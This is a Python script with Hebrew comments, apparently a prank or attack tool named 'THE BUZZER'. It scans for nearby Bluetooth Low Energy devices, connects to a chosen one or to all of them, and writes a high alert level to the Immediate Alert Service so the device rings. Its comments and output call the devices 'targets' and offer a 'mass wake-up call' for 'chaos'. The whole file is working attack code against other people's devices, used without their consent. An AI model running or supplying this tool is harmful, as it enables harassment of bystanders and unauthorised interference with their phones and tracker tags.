import asyncio
from bleak import BleakScanner, BleakClient
import os
import sys

# --- הגדרות התקיפה ---
# זה ה-UUID הבינלאומי של "תעשה רעש עכשיו"
IAS_SERVICE_UUID = "00001802-0000-1000-8000-00805f9b34fb"
ALERT_LEVEL_CHAR_UUID = "00002a06-0000-1000-8000-00805f9b34fb"

# רמות רעש: 0=שקט, 1=בינוני, 2=גבוה
HIGH_ALERT = b'\x02' 

# --- צבעים ---
GREEN = '\033[92m'
RED = '\033[91m'
YELLOW = '\033[93m'
CYAN = '\033[96m'
BOLD = '\033[1m'
RESET = '\033[0m'
CLEAR = 'cls' if os.name == 'nt' else 'clear'

async def try_trigger_alarm(device):
    print(f"\n{YELLOW}[*] TARGETING: {device.name or device.address} | RSSI: {device.rssi}{RESET}")
    print(f"{YELLOW}[*] Initiating Connection Protocol...{RESET}")
    
    try:
        async with BleakClient(device, timeout=7.0) as client:
            print(f"{GREEN}[+] Connected! Scanning for Vulnerable Services...{RESET}")
            
            # בדיקה אם המכשיר תומך בשירות ההתראה
            services = client.services
            target_service = None
            
            for s in services:
                if str(s.uuid) == IAS_SERVICE_UUID:
                    target_service = s
                    break
            
            if target_service:
                print(f"{BOLD}{GREEN}[!!!] VULNERABILITY FOUND: Immediate Alert Service (IAS){RESET}")
                print(f"{RED}[*] SENDING HIGH ALERT COMMAND...{RESET}")
                
                # שליחת הפקודה: "תצפצף!"
                await client.write_gatt_char(ALERT_LEVEL_CHAR_UUID, HIGH_ALERT, response=True)
                
                print(f"{BOLD}{CYAN}>>> PACKET SENT. IF SUPPORTED, DEVICE IS RINGING.{RESET}")
            else:
                print(f"{RED}[-] Target is secure. No Alert Service found.{RESET}")
                
    except Exception as e:
        print(f"{RED}[!] CONNECTION REJECTED.{RESET}")
        # רוב המכשירים יזרקו אותנו כאן
        pass

async def main():
    os.system(CLEAR)
    print(f"{BOLD}{RED}===============================================")
    print(f"   📢   THE BUZZER: PROXIMITY ALERT SYSTEM")
    print(f"==============================================={RESET}")
    print(f"{YELLOW}[*] Scanning for potential targets...{RESET}")
    
    # סריקה
    devices = await BleakScanner.discover(timeout=5.0, return_adv=True)
    sorted_items = sorted(devices.values(), key=lambda x: x[1].rssi, reverse=True)
    
    targets = []
    
    print(f"\n{CYAN}ID  | RSSI | NAME{RESET}")
    print("-" * 40)
    
    i = 0
    for device, adv in sorted_items:
        if adv.rssi < -90: continue
        name = device.name or "Unknown"
        print(f"{i:<3} | {adv.rssi:<4} | {name}")
        targets.append(device)
        i += 1
        
    print("-" * 40)
    print("WARNING: This attempts to trigger the 'Immediate Alert' service.")
    print("Most modern phones will block this. IoT tags might react.")
    
    choice = input(f"\n{BOLD}Select Target ID to BUZZ (or 'all' for chaos): {RESET}")
    
    if choice.lower() == 'all':
        print(f"\n{RED}[!!!] LAUNCHING MASS WAKE-UP CALL...{RESET}")
        for t in targets:
            await try_trigger_alarm(t)
    else:
        try:
            target_id = int(choice)
            if 0 <= target_id < len(targets):
                await try_trigger_alarm(targets[target_id])
        except:
            print("Invalid input.")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nAborted.")